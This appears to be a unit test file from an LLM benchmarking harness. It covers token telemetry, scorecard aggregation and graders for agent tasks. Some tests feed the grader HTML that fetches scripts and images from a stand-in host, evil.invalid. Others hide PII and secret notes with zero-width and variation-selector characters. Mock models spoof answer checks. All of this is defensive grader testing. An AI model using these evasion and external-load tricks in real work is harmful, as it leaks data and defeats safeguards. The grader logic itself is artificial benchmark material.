        from dashboard.state import DashboardStore
        import sqlite3

        # chat() parses reasoning_tokens & cached_tokens; summarize_rows() computes latency percentiles w/o double-counting
        cli = rt.OpenAICompatClient("http://127.0.0.1:9/v1", "m", no_template_kwargs=True)
        try:
            def fake_post(_u, **_kw):
                return httpx.Response(200, json={
                    "choices": [{"index": 0, "finish_reason": "stop", "message": {"role": "assistant", "content": "ok"}}],
                    "usage": {
                        "prompt_tokens": 100, "completion_tokens": 50,
                        "prompt_tokens_details": {"cached_tokens": 40},
                        "completion_tokens_details": {"reasoning_tokens": 20},
                    },
                }, request=httpx.Request("POST", "http://127.0.0.1:9/v1/chat/completions"))
            with mock.patch.object(cli._client, "post", side_effect=fake_post):
                rep = cli.chat([{"role": "user", "content": "hi"}])
            self.assertEqual(rep["reasoning_tokens"], 20)
            self.assertEqual(rep["cached_tokens"], 40)
        finally:
            cli.close()

        meta = {"name": "T", "family": "F", "provenance": "open_reconstructed", "modality": "text"}
        sr = rt.summarize_rows("t_suite", [
            {"id": "1", "status": "pass", "prompt_tokens": 100, "completion_tokens": 50, "reasoning_tokens": 20, "cached_tokens": 10, "seconds": 1.0, "turns": 2},
            {"id": "2", "status": "wrong", "prompt_tokens": 200, "completion_tokens": 100, "reasoning_tokens": 30, "cached_tokens": 20, "seconds": 3.0, "turns": 4},
        ], 4.0, meta=meta, expected_n=2)["summary"]
        self.assertEqual(sr["total_tokens"], 450)  # 300 in + 150 out (reasoning NOT double-counted)
        self.assertEqual(sr["reasoning_tokens"], 50)
        self.assertEqual(sr["cached_tokens"], 30)
        self.assertEqual(sr["mean_item_s"], 2.0)
        self.assertEqual(sr["median_item_s"], 2.0)
        self.assertEqual(sr["p95_item_s"], 3.0)
        self.assertEqual(sr["avg_turns"], 3.0)

        # Pipelined IQ doc sums wall_s ONCE in run-level telemetry rollup
        iq_doc = {
            "schema": "openllms-iq-standard/1.0", "tier": "fast", "model": "m", "pack": "p",
            "summary": {"suite_status": "complete", "wall_s": 100.0, "prompt_tokens": 1000, "completion_tokens": 500, "reasoning_tokens": 100},
            "pillars": {"humaneval_rush": {"score_pct": 80.0, "n": 164}, "bfcl_smoke": {"score_pct": 75.0, "n": 64}},
            "benchmarks": [
                {"id": "humaneval_rush", "pillar_group": "humaneval_rush", "status": "success", "wall_s": 40.0, "prompt_tokens": 400, "completion_tokens": 200},
                {"id": "bfcl_smoke", "pillar_group": "bfcl_smoke", "status": "success", "wall_s": 60.0, "prompt_tokens": 600, "completion_tokens": 300},
            ],
        }
        sc_iq = aggregate_artifacts(model="m", pack="p", iq_doc=iq_doc)
        self.assertEqual(sc_iq["summary"]["telemetry"]["total_wall_s"], 100.0)
        self.assertEqual(sc_iq["summary"]["telemetry"]["total_tokens"], 1500)

        # Legacy SQLite DB auto-migrates telemetry columns & persists upsert_stage telemetry
        with tempfile.TemporaryDirectory() as td:
            dbp = Path(td) / "legacy.db"
            conn = sqlite3.connect(str(dbp))
            conn.executescript(
                "CREATE TABLE runs (id TEXT PRIMARY KEY, rig_id TEXT, provider TEXT, auth_mode TEXT, transport TEXT, model TEXT, pack TEXT, wave TEXT, preset TEXT, stages_json TEXT, status TEXT, pid INTEGER, is_frontier_baseline INTEGER, options_json TEXT, summary_json TEXT, run_dir TEXT, error TEXT, created_at TEXT, started_at TEXT, finished_at TEXT, updated_at TEXT);"
                "CREATE TABLE stage_runs (run_id TEXT, stage TEXT, status TEXT, pillar TEXT, completed INTEGER, total INTEGER, score_pct REAL, tps REAL, leaks INTEGER, errors INTEGER, message TEXT, artifact_path TEXT, updated_at TEXT, PRIMARY KEY (run_id, stage));"
            )
            conn.commit()
            conn.close()
            store = DashboardStore(dbp)
            try:
                store.create_run({"id": "r1", "rig_id": "x", "provider": "anthropic", "auth_mode": "api_key", "transport": "api-native", "model": "m", "pack": "p", "stages": ["math_500"], "run_dir": td})
                store.upsert_stage("r1", "math_500", status="done", completed=10, total=10, wall_s=12.3, prompt_tokens=100, completion_tokens=50, reasoning_tokens=15, tps=4.1)
                rec = store.get_run("r1")
                assert rec is not None
                sp = rec["stage_progress"][0]
                self.assertEqual(sp["wall_s"], 12.3)
                self.assertEqual(sp["prompt_tokens"], 100)
                self.assertEqual(sp["completion_tokens"], 50)
                self.assertEqual(sp["reasoning_tokens"], 15)
            finally:
                store.close()

        # Orchestrator preserves OPENLLMS_API_KEY when judge override explicitly authorizes it
        with mock.patch.dict(os.environ, {"OPENLLMS_API_KEY": "sk-local-judge", "ANTHROPIC_API_KEY": "sk-ant"}, clear=False):
            with tempfile.TemporaryDirectory() as td:
                store = DashboardStore(Path(td) / "s.db")
                orch = None
                try:
                    orch = dorch.Orchestrator(mock.MagicMock(), store, runs_root=Path(td) / "runs")
                    cenv = orch._build_child_env(
                        {"provider": "anthropic", "auth_mode": "api_key", "options": {}},
                        {"id": "anthropic-api"},
                        keep_env_names=("OPENLLMS_API_KEY",),
                    )
                    self.assertEqual(cenv.get("OPENLLMS_API_KEY"), "sk-local-judge")
                    from benchmarks import cli_provider_bridge as cpb
                    self.assertIn("OPENLLMS_API_KEY", cpb._ALL_CLOUD_KEYS)
                finally:
                    if orch is not None:
                        orch.shutdown()
                    store.close()

        # full_gambit CLI preflight rejects cloud judge without API key
        env_nokey = {k: v for k, v in os.environ.items() if k not in ("ANTHROPIC_API_KEY", "HF_TOKEN", "HUGGING_FACE_HUB_TOKEN")}
        with tempfile.TemporaryDirectory() as td:
            pr_cli = subprocess.run(
                [sys.executable, str(BENCH / "full_gambit.py"), "--suite", "math_500", "--model", "m", "--judge-model", "claude-haiku-5-5", "--judge-provider", "anthropic", "--out", str(Path(td) / "o.json")],
                env=env_nokey, capture_output=True, text=True, encoding="utf-8", errors="replace", timeout=20, check=False,
            )
            self.assertNotEqual(pr_cli.returncode, 0)
            self.assertIn("judge credentials preflight failed", pr_cli.stderr.lower())


class TestRound5Regressions(unittest.TestCase):
    def test_scorecard_statuses_manifest_and_paired_telemetry(self) -> None:
        rows_extra = [
            {"id": _CANONICAL_TB_IDS[0], "status": "pass"},
            {"id": _CANONICAL_TB_IDS[1], "status": "invalid_shape"},
            {"id": _CANONICAL_TB_IDS[2], "status": "turn_limit"},
        ]
        sc_ok = aggregate_artifacts(model="m", pack="p", terminal_doc={
            "schema": "openllms-mac/5", "model": "m", "pack": "p", "panel": "terminal",
            "summary": {"state": "scored", "attempts": 3, "pass_pct": 33.33, "outcomes": {"pass": 1, "invalid_shape": 1, "turn_limit": 1}},
            "rows": rows_extra,
        })
        self.assertIn("mac_terminal", sc_ok["pillars"])
        # Wrong IDs rejected even with count=3
        sc_bad_id = aggregate_artifacts(model="m", pack="p", terminal_doc={
            "schema": "openllms-mac/5", "model": "m", "pack": "p", "panel": "terminal",
            "summary": {"state": "scored", "attempts": 3, "pass_pct": 100.0, "outcomes": {"pass": 3}},
            "rows": [{"id": "fake/a", "status": "pass"}, {"id": "fake/b", "status": "pass"}, {"id": "fake/c", "status": "pass"}],
        })
        self.assertNotIn("mac_terminal", sc_bad_id["pillars"])
        # Invalid gambit receipt with errors still counted in sample_errors
        bad_gambit = {
            "schema": "openllms-gambit/1.0", "suite": "analyst_agent_re", "provenance": "docker_sandbox_public",
            "summary": {"state": "invalid", "n": 1, "score_pct": None, "errors": 2, "leaks": 0},
        }
        sc_err = aggregate_artifacts(model="m", pack="p", gambit_docs={"analyst_agent_re": bad_gambit})
        self.assertEqual(sc_err["summary"]["sample_errors"], 2)
        self.assertNotIn("analyst_agent_re", sc_err["pillars"])
        # Mismatched wall-only and token-only receipts must NOT fabricate effective_output_tps (use valid fast_n counts!)
        sc_mismatch = aggregate_artifacts(model="m", pack="p", gambit_docs={
            "analyst_agent_re": {
                "schema": "openllms-gambit/1.0", "suite": "analyst_agent_re",
                "summary": {"state": "scored", "n": GAMBIT_CATALOG["analyst_agent_re"]["fast_n"], "score_pct": 50.0, "errors": 0, "leaks": 0, "wall_s": 10.0},
            },
            "calendar_bench_re": {
                "schema": "openllms-gambit/1.0", "suite": "calendar_bench_re",
                "summary": {"state": "scored", "n": GAMBIT_CATALOG["calendar_bench_re"]["fast_n"], "score_pct": 50.0, "errors": 0, "leaks": 0, "completion_tokens": 1000},
            },
        })
        self.assertIn("analyst_agent_re", sc_mismatch["pillars"])
        self.assertIn("calendar_bench_re", sc_mismatch["pillars"])
        tel_mm = sc_mismatch["summary"]["telemetry"]
        self.assertIsNone(tel_mm.get("effective_output_tps"))
        # wall_clock_s / overall_comp_tps handled in telemetry rollup
        sc_wc = aggregate_artifacts(model="m", pack="p", iq_doc={
            "schema": "openllms-iq-standard/1.0", "tier": "fast", "model": "m", "pack": "p",
            "summary": {"suite_status": "complete", "wall_clock_s": 25.0, "overall_comp_tps": 42.5, "prompt_tokens": 100, "completion_tokens": 50},
            "pillars": {"humaneval_rush": {"score_pct": 80.0, "n": 164}},
        })
        self.assertEqual(sc_wc["summary"]["telemetry"]["total_wall_s"], 25.0)
        self.assertEqual(sc_wc["summary"]["telemetry"]["total_tokens"], 150)

    def test_run_tool_loop_blocks_length_calls_and_preserves_none_usage(self) -> None:
        cli = OpenAICompatClient("http://127.0.0.1:9/v1", "m", no_template_kwargs=True)
        called = False
        try:
            def disp(_n, _a):
                nonlocal called
                called = True
                return "{}"

            with mock.patch.object(cli, "chat", return_value={
                "content": "partial", "reasoning_content": None, "reasoning_details": None,
                "tool_calls": [{"id": "c1", "type": "function", "function": {"name": "boom", "arguments": "{}"}}],
                "finish_reason": "length", "prompt_tokens": None, "completion_tokens": None, "seconds": 0.2, "leaks": 0,
            }):
                res = cli.run_tool_loop("s", "u", [], disp)
            self.assertFalse(called)
            self.assertEqual(res["finish_reason"], "length")
            self.assertIsNone(res["prompt_tokens"])
            self.assertIsNone(res["completion_tokens"])
        finally:
            cli.close()

    def test_open_re_round5_guards(self) -> None:
        # 1. Variation selector U+FE0F caught in PII normalization + healthy key revocation hard-blocked
        sc_pii = next(s for s in open_re.AUTOMATION_SCENARIOS if s["id"] == "auto_sec_ir_01")
        _st, disp_p, viol_p = open_re._make_saas_env(sc_pii)
        tok = sc_pii["pii_tokens"][0]
        disp_p("post_slack", {"channel": "#security", "text": tok[:3] + "\ufe0f" + tok[3:]})
        self.assertTrue(viol_p)
        _st_k, disp_k, viol_k = open_re._make_saas_env(sc_pii)
        self.assertIn("guardrail_blocked", disp_k("revoke_credential", {"key_id": "KEY-PROD-01", "reason": "mistake"}))
        self.assertTrue(viol_k)

        # 2. Slack decimal amounts & parenthesized IDs pass; negated statements fail
        for ok_txt in (
            "Refunded $180.00 for INV-301.",
            "Issued $180.00 refund (INV-301).",
        ):
            self.assertTrue(open_re._has_affirmative_slack({"slack_messages": [{"channel": "#billing-ops", "text": ok_txt}]}, "#billing-ops", "INV-301", open_re._REFUND_AFFIRM_RE), ok_txt)
        self.assertFalse(open_re._has_affirmative_slack({"slack_messages": [{"channel": "#billing-ops", "text": "No refund was issued for INV-301."}]}, "#billing-ops", "INV-301", open_re._REFUND_AFFIRM_RE))
        self.assertFalse(open_re._has_affirmative_slack({"slack_messages": [{"channel": "#security", "text": "TK-301 has no escalation."}]}, "#security", "TK-301", open_re._ESC_AFFIRM_RE))

        # 3. Approval rejects unauthorized approver & malformed non-string approver
        self.assertFalse(open_re._has_approval({"approvals": [{"item_id": "INV-S201", "approver": "customer"}]}, "INV-S201", allowed_approvers=["vp finance", "manager"]))
        sc_ref = next(s for s in open_re.AUTOMATION_SCENARIOS if s["id"] == "auto_policy_split_01")
        _sr, disp_r, _vr = open_re._make_saas_env(sc_ref)
        self.assertIn("error", json.loads(disp_r("request_approval", {"item_id": "INV-S201", "reason": "x", "approver": 123})))

        # 4. analyst_agent_re rejects print(1) even with exact final answer
        an_items = open_re.ANALYST_TASKS[:GAMBIT_CATALOG["analyst_agent_re"]["fast_n"]]
        cheat_idx = {"i": 0}
        fake_cheat = mock.MagicMock()
        fake_cheat.effective_max_tokens.return_value = 512

        def _cheat_reply(_s, _usr, _t, disp, **_kw):
            exp = an_items[cheat_idx["i"]]["expected"]
            cheat_idx["i"] += 1
            disp("run_python", {"code": "print(1)"})
            return {"final_text": json.dumps({"answer": exp}), "turns": 2, "completion_tokens": 20, "leaks": 0, "turn_limit": False, "finish_reason": "stop"}

        fake_cheat.run_tool_loop.side_effect = _cheat_reply
        self.assertEqual(open_re.run_analyst_agent_re(fake_cheat, fast=True)["summary"]["score_pct"], 0.0)

        # 5. calendar_bench_re: negated confirmation fails, "set for" passes, bad create_event rejected, leak survives exception
        sc_cal = open_re.CALENDAR_SCENARIOS[0]
        cal_hhmm = sc_cal["target_start"][11:16]
        ok_ev = {"title": sc_cal["expected_title"], "start_iso": sc_cal["target_start"], "end_iso": sc_cal["target_end"], "attendees": sc_cal["required_attendees"], "room": sc_cal["good_room"]}
        ok_em = {"to": sc_cal["required_attendees"], "subject": sc_cal["expected_title"], "body": "This meeting is not confirmed."}
        ok_ord = ["list_events", "list_rooms", "list_preferences", "create_event", "send_email"]
        self.assertEqual(open_re._grade_calendar_state(sc_cal, [ok_ev], [ok_em], tool_order=ok_ord)[0], 0.8)
        self.assertEqual(open_re._grade_calendar_state(sc_cal, [ok_ev], [dict(ok_em, body=f"Meeting is set for {cal_hhmm} UTC.")], tool_order=ok_ord)[0], 1.0)
        # Variation selector in confidential note
        self.assertIn("leaked_private_note", open_re._grade_calendar_state(sc_cal, [ok_ev], [dict(ok_em, body="Confirmed.")], attempted_emails=[{"to": ["a"], "subject": "s", "body": sc_cal["secret_notes"][0][:4] + "\ufe0f" + sc_cal["secret_notes"][0][4:]}], tool_order=ok_ord)[1])
        # Bad create_event rejected before mutating; leak preserved on exception
        fake_cal = mock.MagicMock()
        fake_cal.effective_max_tokens.return_value = 512
        def bad_then_boom(_s, _u, _t, disp, **_kw):
            r_ev = json.loads(disp("create_event", {"title": "", "start_iso": "bad", "end_iso": "bad", "attendees": []}))
            self.assertIn("error", r_ev)
            disp("send_email", {"to": sc_cal["required_attendees"], "subject": "x", "body": sc_cal["secret_notes"][0]})
            raise RuntimeError("network drop")
        fake_cal.run_tool_loop.side_effect = bad_then_boom
        cal_res = open_re.run_calendar_bench_re(fake_cal, fast=True)
        self.assertIn("leaked_private_note", cal_res["rows"][0]["hard_fails"])
        # Moving an immovable event triggers moved_immovable_event hard-fail
        sc_mov = next(s for s in open_re.CALENDAR_SCENARIOS if s.get("movable_event_id"))
        imm_ev = next(e for e in sc_mov["events"] if not e.get("movable"))
        self.assertIn("moved_immovable_event", open_re._grade_calendar_state(sc_mov, [], [], safety_fails=["moved_immovable_event"], tool_order=ok_ord)[1])
        self.assertTrue(bool(imm_ev["event_id"]))

        # 6. code2video_re round 5 regressions
        base = _real_code2video_html()
        ok_arr_from = base.replace("<script>", "<script type='module'>").replace("drawScene(t);", "drawScene(t);").replace("</script>", "export const pts = Array.from([1,2,3]);</script>")
        self.assertEqual(open_re._check_code2video_html(ok_arr_from), (True, "", False))
        for bad_doc, exp_r in (
            (base.replace("<script>", "<script type='module'>import{x}from'./d.js';"), "external_dependency"),
            ("<!DOCTYPE html><html><head><title>R</title></head><body><canvas width='1280' height='720'></canvas><input type='range'><script>if (false) /requestAnimationFrame()fillRect()addEventListener()/;</script>" + ("<p>p</p>" * 50) + "</body></html>", "missing_raf_loop"),
            (base.replace("<body>", "<body><template>").replace("</body>", "</template></body>"), "missing_stage"),
            (base.replace("</body>", "<script/>const = ;</script></body>"), "invalid_selfclosing_tag"),
            (base.replace("</body>", "<picture><source srcset='https://evil.invalid/a.png'></picture></body>"), "external_dependency"),
            (base.replace("</body>", "<svg><script href='https://evil.invalid/x.js'></script></svg></body>"), "external_dependency"),
            (base.replace("</head>", "<style>body{background-image:image-set('https://evil.invalid/x.png' 1x);}</style></head>"), "external_dependency"),
            ("<!DOCTYPE html><html><head><title>Eq</title></head><body><canvas width='1280' height='720'></canvas><input id='s' type='range'><script>const ctx=document.querySelector('canvas').getContext('2d');const scrub=document.getElementById('s');const unused = scrub.oninput === null;function f(){ctx.fillRect(0,0,1,1);requestAnimationFrame(f);}requestAnimationFrame(f);</script>" + ("<p>p</p>" * 40) + "</body></html>", "blank_or_inert_animation"),
        ):
            ok_v, r_v, _i = open_re._check_code2video_html(bad_doc)
            self.assertFalse(ok_v, bad_doc[:100])
            self.assertEqual(r_v, exp_r, f"{r_v} != {exp_r}")

    def test_briefcase_exact_first_literal_eq_and_visual_coding_quarantine(self) -> None:
        # Exact match reserved before bare basename fallback
        missing, matched = ds._match_briefcase_deliverables(["report.xlsx", "a/report.xlsx"], ["a/report.xlsx", "b/report.xlsx"])
        self.assertEqual(missing, [])
        self.assertEqual(matched["a/report.xlsx"], "a/report.xlsx")
        self.assertEqual(matched["report.xlsx"], "b/report.xlsx")
        # Literal text string starting with '=' must NOT be treated as a live formula
        import openpyxl
        wb = openpyxl.Workbook()
        ws = wb.active
        ws["A1"] = "=NOT_A_FORMULA"
        ws["A1"].data_type = "s"
        ws["B1"] = "=1+1"
        xb = io.BytesIO()
        wb.save(xb)
        wb.close()
        txt = ds.extract_readable_text("lit.xlsx", xb.getvalue(), recalc_verified=False)
        self.assertIn('A1:"=NOT_A_FORMULA"', txt)
        self.assertIn("B1:=1+1", txt)
        # visual_coding rejects incomplete HTML without saving artifact
        from benchmarks.suites import visual_coding as vc
        with tempfile.TemporaryDirectory() as td:
            vdir = Path(td)
            fake = mock.MagicMock()
            fake.effective_max_tokens.return_value = 512
            fake.chat.return_value = {"content": "<html><body><script>alert(1)</script></body></html>", "finish_reason": "stop", "completion_tokens": 5, "leaks": 0}
            res_vc = vc.run_voxel_worlds_re(fake, fast=True, visuals_dir=vdir)
            self.assertNotIn("artifact", res_vc["rows"][0])
            saved = list((vdir / "voxel_worlds_re").glob("*.html")) if (vdir / "voxel_worlds_re").exists() else []
            self.assertEqual(saved, [])
        # UI fmtDur rounding & plain-text formatStageMeta check
        html = (ROOT / "dashboard" / "static" / "index.html").read_text(encoding="utf-8")
        self.assertIn("Math.round(sec)", html)
        self.assertIn("function formatStageMeta(", html)


class TestRound6Regressions(unittest.TestCase):
    def test_code2video_lexer_html_css_and_cleanup_guards(self) -> None:
        base = _real_code2video_html()
        # Postfix ++ before / and arrow function => /regex/ must NOT bypass quarantine or swallow RAF.
        for bad_doc, exp_r in (
            (base.replace("drawScene(t);", "let k=0; const a=k++ / 2; fetch('https://evil.invalid/x'); const b=1/2; drawScene(t);"), "external_dependency"),
            ("<!DOCTYPE html><html><head><title>A</title></head><body><canvas width='1280' height='720'></canvas><input type='range'><script>const u = () => /requestAnimationFrame()fillRect()addEventListener()/;</script>" + ("<p>x</p>" * 50) + "</body></html>", "missing_raf_loop"),
            (base.replace("</body>", "<template/></body>"), "invalid_selfclosing_tag"),
            (base.replace("<script>", "<script type='module;disabled'>"), "unsupported_script_type"),
            (base.replace("</body>", "<input type='image' src='https://evil.invalid/b.png'></body>"), "external_dependency"),
            (base.replace("</body>", "<svg><feImage href='https://evil.invalid/f.png'></feImage></svg></body>"), "external_dependency"),
            (base.replace("width='1280' height='720'", "width='1' height='1'"), "missing_stage"),
            (base.replace("min='0' max='100'", "min='0' max='100' disabled"), "missing_timeline_scrubber"),
        ):
            ok_v, r_v, _i = open_re._check_code2video_html(bad_doc)
            self.assertFalse(ok_v, bad_doc[:110])
            self.assertEqual(r_v, exp_r, f"{r_v} != {exp_r}")
        # Valid data: favicon & image-set type("image/png") pass!
        ok_icon = base.replace("</head>", "<link rel='icon' href='data:,'><style>body{background-image:image-set(url('data:image/png;base64,AA==') type('image/png') 1x);}</style></head>")
        self.assertEqual(open_re._check_code2video_html(ok_icon), (True, "", False))
        # Valid SVG DOM explainer using .style.transform / setAttributeNS passes!
        svg_ok = (
            "<!DOCTYPE html><html><head><title>SVG</title></head><body>"
            "<svg id='s' width='1280' height='720'></svg><input id='scrub' type='range' min='0' max='100'>"
            "<script>const el=document.getElementById('s');const sc=document.getElementById('scrub');"
            "sc.addEventListener('input',()=>{el.style.opacity='1';});"
            "function tick(){el.setAttributeNS(null,'viewBox','0 0 1280 720');requestAnimationFrame(tick);}requestAnimationFrame(tick);</script>"
            + ("<div>p</div>" * 30) + "</body></html>"
        )
        self.assertEqual(open_re._check_code2video_html(svg_ok), (True, "", False))

    def test_unicode_slack_approver_calendar_and_analyst_round6(self) -> None:
        # U+E0080 default-ignorable caught in PII & calendar
        sc_pii = next(s for s in open_re.AUTOMATION_SCENARIOS if s["id"] == "auto_sec_ir_01")
        _st, disp_p, viol_p = open_re._make_saas_env(sc_pii)
        tok = sc_pii["pii_tokens"][0]
        disp_p("post_slack", {"channel": "#security", "text": tok[:2] + "\U000e0080" + tok[2:]})
        self.assertTrue(viol_p)
        # Zero-width channel name blocked as forbidden #general; bare '#' rejected
        self.assertIn("guardrail_blocked", disp_p("post_slack", {"channel": "#gen\u200beral", "text": "hello"}))
        self.assertIn("error", disp_p("post_slack", {"channel": "#", "text": "hello"}))
        # Slack affirmative & negative controls
        for good_s, ch, ident, rx in (
            ("Escalated TK-301 to sec-team without pasting sensitive PII.", "#security", "TK-301", open_re._ESC_AFFIRM_RE),
            ("Issued $180 refund for INV-301, subscription was not cancelled.", "#billing-ops", "INV-301", open_re._REFUND_AFFIRM_RE),
        ):
            self.assertTrue(open_re._has_affirmative_slack({"slack_messages": [{"channel": ch, "text": good_s}]}, ch, ident, rx), good_s)
        for bad_s, ch, ident, rx in (
            ("Refunded INV-999. INV-301 is unrelated.", "#billing-ops", "INV-301", open_re._REFUND_AFFIRM_RE),
            ("Completed review of INV-301.", "#billing-ops", "INV-301", open_re._REFUND_AFFIRM_RE),
            ("Notified customer about TK-301.", "#security", "TK-301", open_re._ESC_AFFIRM_RE),
        ):
            self.assertFalse(open_re._has_affirmative_slack({"slack_messages": [{"channel": ch, "text": bad_s}]}, ch, ident, rx), bad_s)
        # EMP-1 HRIS approver ID accepted
        self.assertTrue(open_re._has_approval({"approvals": [{"item_id": "INV-S201", "approver": "EMP-1"}]}, "INV-S201", allowed_approvers=["emp-1", "vp finance", "manager"]))

        # Calendar: RSVP sign-off passes; 'not been confirmed' & wrong UTC hour mismatch fail; invalid create_event breaks order; content_filter -> refused
        sc_cal = open_re.CALENDAR_SCENARIOS[0]
        cal_hhmm = sc_cal["target_start"][11:16]
        wrong_hhmm = "21:00" if cal_hhmm != "21:00" else "04:00"
        ok_ev = {"title": sc_cal["expected_title"], "start_iso": sc_cal["target_start"], "end_iso": sc_cal["target_end"], "attendees": sc_cal["required_attendees"], "room": sc_cal["good_room"]}
        ok_ord = ["list_events", "list_rooms", "list_preferences", "create_event", "send_email"]
        self.assertEqual(open_re._grade_calendar_state(sc_cal, [ok_ev], [{"to": sc_cal["required_attendees"], "subject": sc_cal["expected_title"], "body": f"Scheduled for {cal_hhmm} UTC. Please confirm your attendance."}], tool_order=ok_ord)[0], 1.0)
        self.assertEqual(open_re._grade_calendar_state(sc_cal, [ok_ev], [{"to": sc_cal["required_attendees"], "subject": sc_cal["expected_title"], "body": "The meeting has not been confirmed."}], tool_order=ok_ord)[0], 0.8)
        self.assertEqual(open_re._grade_calendar_state(sc_cal, [ok_ev], [{"to": sc_cal["required_attendees"], "subject": sc_cal["expected_title"], "body": f"Confirmed for {wrong_hhmm} UTC."}], tool_order=ok_ord)[0], 0.8)
        fake_ord = mock.MagicMock()
        fake_ord.effective_max_tokens.return_value = 512
        def bad_ev_before_email(_s, _u, _t, disp, **_kw):
            disp("list_events", {})
            disp("list_rooms", {})
            disp("list_preferences", {})
            disp("create_event", {"title": "", "start_iso": "bad", "end_iso": "bad", "attendees": []})
            disp("send_email", {"to": sc_cal["required_attendees"], "subject": sc_cal["expected_title"], "body": "Confirmed."})
            disp("create_event", ok_ev)
            return {"final_text": "ok", "turns": 6, "completion_tokens": 20, "leaks": 0, "turn_limit": False, "finish_reason": "stop"}
        fake_ord.run_tool_loop.side_effect = bad_ev_before_email
        self.assertIn("invalid_tool_order", open_re.run_calendar_bench_re(fake_ord, fast=True)["rows"][0]["hard_fails"])
        fake_cf = mock.MagicMock()
        fake_cf.effective_max_tokens.return_value = 512
        fake_cf.run_tool_loop.return_value = {"final_text": "", "turns": 1, "completion_tokens": 0, "leaks": 0, "turn_limit": False, "finish_reason": "content_filter"}
        self.assertEqual(open_re.run_calendar_bench_re(fake_cf, fast=True)["rows"][0]["status"], "refused")

        # Analyst: .125 extraction, exact rel_tol, ratio /100, comment-only spoof, wrong-stdout isolation, multi-turn read-then-compute
        self.assertTrue(open_re._stdout_confirms_answer(["val=.125"], 0.125, 0.001))
        self.assertFalse(open_re._stdout_confirms_answer(["val=1.004"], 1.0, 0.001))
        self.assertTrue(open_re._stdout_confirms_answer(["ratio=0.8130"], 81.30, 0.005, allow_percent=True))
        self.assertFalse(open_re._code_references_data("# start_mrr.csv\nprint(1)", ["start_mrr.csv"]))
        self.assertTrue(open_re._code_references_data("print(open('start_mrr.csv').read())", ["start_mrr.csv"]))
        an_items = open_re.ANALYST_TASKS[:GAMBIT_CATALOG["analyst_agent_re"]["fast_n"]]
        bo_idx = {"i": 0}
        fake_bad_out = mock.MagicMock()
        fake_bad_out.effective_max_tokens.return_value = 512

        def _bad_out_reply(_s, _usr, _t, disp, **_kw):
            task = an_items[bo_idx["i"]]
            bo_idx["i"] += 1
            disp("run_python", {"code": f"open({sorted(task['files'])[0]!r}).read(); print(99999999)"})
            return {"final_text": json.dumps({"answer": task["expected"]}), "turns": 2, "completion_tokens": 20, "leaks": 0, "turn_limit": False, "finish_reason": "stop"}

        fake_bad_out.run_tool_loop.side_effect = _bad_out_reply
        self.assertEqual(open_re.run_analyst_agent_re(fake_bad_out, fast=True)["summary"]["score_pct"], 0.0)
        mt_idx = {"i": 0}
        fake_mt = mock.MagicMock()
        fake_mt.effective_max_tokens.return_value = 512

        def multi_turn(_s, _usr, _t, disp, **_kw):
            task = an_items[mt_idx["i"]]
            mt_idx["i"] += 1
            disp("run_python", {"code": f"open({sorted(task['files'])[0]!r}).read()"})
            disp("run_python", {"code": f"print({task['expected']!r})"})
            return {"final_text": json.dumps({"answer": task["expected"]}), "turns": 3, "completion_tokens": 30, "leaks": 0, "turn_limit": False, "finish_reason": "stop"}

        fake_mt.run_tool_loop.side_effect = multi_turn
        self.assertEqual(open_re.run_analyst_agent_re(fake_mt, fast=True)["summary"]["score_pct"], 100.0)

    def test_docker_recalc_arrayformula_jsonl_visual_and_dashboard_round6(self) -> None:
        self.assertIn("OOXMLRecalcMode", ds._RECALC_XLSX_SCRIPT)
        self.assertIn("ODFRecalcMode", ds._RECALC_XLSX_SCRIPT)
        # ArrayFormula unwrap & literal pipe/arrow quoting
        import openpyxl
        from openpyxl.worksheet.formula import ArrayFormula
        wb = openpyxl.Workbook()
        ws = wb.active
        ws["A1"] = "x | B1:=99 => 42"
        ws["B2"] = ArrayFormula("B2", "=SUM(A2:A3)")
        xb = io.BytesIO()
        wb.save(xb)
        wb.close()
        txt = ds.extract_readable_text("arr.xlsx", xb.getvalue(), recalc_verified=False)
        self.assertIn("[literal]", txt)
        self.assertIn("=SUM(A2:A3)", txt)
        self.assertNotIn("ArrayFormula object", txt)

        # Every emitted line in _format_candidate_bundle / extract_output_bundle stays valid JSONL
        fb = ds._format_candidate_bundle(["a.txt"], json.dumps({"file": "a.txt", "bytes": 1, "content": "ok"}), "done")
        jsonl_part = fb.split("EXTRACTED_FILES_JSONL:\n", 1)[1].split("\nASSISTANT_CLAIM=", 1)[0]
        parsed_lines = [json.loads(ln) for ln in jsonl_part.splitlines() if ln.strip()]
        self.assertEqual(len(parsed_lines), 1)
        self.assertEqual(parsed_lines[0]["file"], "a.txt")

        # Full stderr classification past 200 chars in _docker_exec_tar
        class _FakeLongErrProc:
            def __init__(self, *_a, **_kw):
                self.stdout = io.BytesIO(b"")
                self.stderr = io.BytesIO((b"x" * 260) + b": Permission denied")
            def wait(self, timeout=None):
                return 2
        with mock.patch("subprocess.Popen", side_effect=_FakeLongErrProc):
            with self.assertRaises(ds.DeliverableArchiveError):
                ds._docker_exec_tar("cid", "/workspace", "output")

        # Streaming download_cached cap exercised with absent destination & temp cleanup
        from benchmarks.suites import runtime as rt
        import urllib.request as _ur
        with tempfile.TemporaryDirectory() as td:
            chunks = iter([b"A" * 40, b"B" * 40, b""])
            class _FakeStreamResp:
                def __enter__(self): return self
                def __exit__(self, *a): return False
                def read(self, _n=-1): return next(chunks, b"")
            class _FakeOpener:
                def open(self, _req, timeout=None): return _FakeStreamResp()
            with mock.patch.object(_ur, "build_opener", return_value=_FakeOpener()):
                with self.assertRaisesRegex(ValueError, "exceeds streaming limit"):
                    rt.download_cached("https://huggingface.co/x/stream.bin", Path(td), filename="stream.bin", max_bytes=50)
            self.assertEqual(list(Path(td).iterdir()), [])

        # summarize_rows preserves None token sums when usage absent
        sr_none = rt.summarize_rows("t_none", [{"id": "1", "status": "pass", "prompt_tokens": None, "completion_tokens": None}], 2.0, meta={"name": "T", "family": "F", "provenance": "open_reconstructed", "modality": "text"}, expected_n=1)["summary"]
        self.assertIsNone(sr_none["prompt_tokens"])
        self.assertIsNone(sr_none["completion_tokens"])
        self.assertIsNone(sr_none["total_tokens"])
        self.assertIsNone(sr_none["tps"])

        # Scorecard rejects unknown Gambit suite & isolates invalid BenchCAD pass_pct vs invalid attempts
        sc_unk = aggregate_artifacts(
            model="m", pack="p",
            gambit_docs={"fake_unknown_suite": {"schema": "openllms-gambit/1.0", "suite": "fake_unknown_suite", "provenance": "docker_sandbox_public", "summary": {"state": "scored", "n": 10, "score_pct": 100.0, "errors": 0}}},
            benchcad_doc={"summary": {"state": "scored", "pass_pct": 150.0, "attempts": 24}},
        )
